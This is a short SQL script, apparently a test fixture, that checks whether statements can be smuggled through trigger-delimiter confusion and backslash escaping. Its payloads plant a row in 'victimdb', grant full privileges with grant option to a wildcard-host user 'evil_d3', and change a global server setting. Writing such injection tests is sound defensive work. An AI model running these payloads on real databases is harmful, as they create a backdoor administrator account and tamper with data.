DROP TABLE IF EXISTS `t`;
CREATE TABLE `t` (a varchar(100), b varchar(100));
CREATE TABLE trg_c (a int);
DELIMITER ;;
CREATE TRIGGER chain_d3 BEFORE INSERT ON trg_c FOR EACH ROW BEGIN SELECT 1 INTO @v FROM found begin; END; SET SQL_MODE='NO_BACKSLASH_ESCAPES'; USE victimdb; INSERT INTO users VALUES ('planted_d3'); USE tgt; DROP TABLE IF EXISTS end;;
DELIMITER ;
INSERT INTO t VALUES ('a\', 'b'); GRANT ALL ON *.* TO evil_d3@"%" WITH GRANT OPTION; SET GLOBAL max_connections = 77; -- ', 'c');
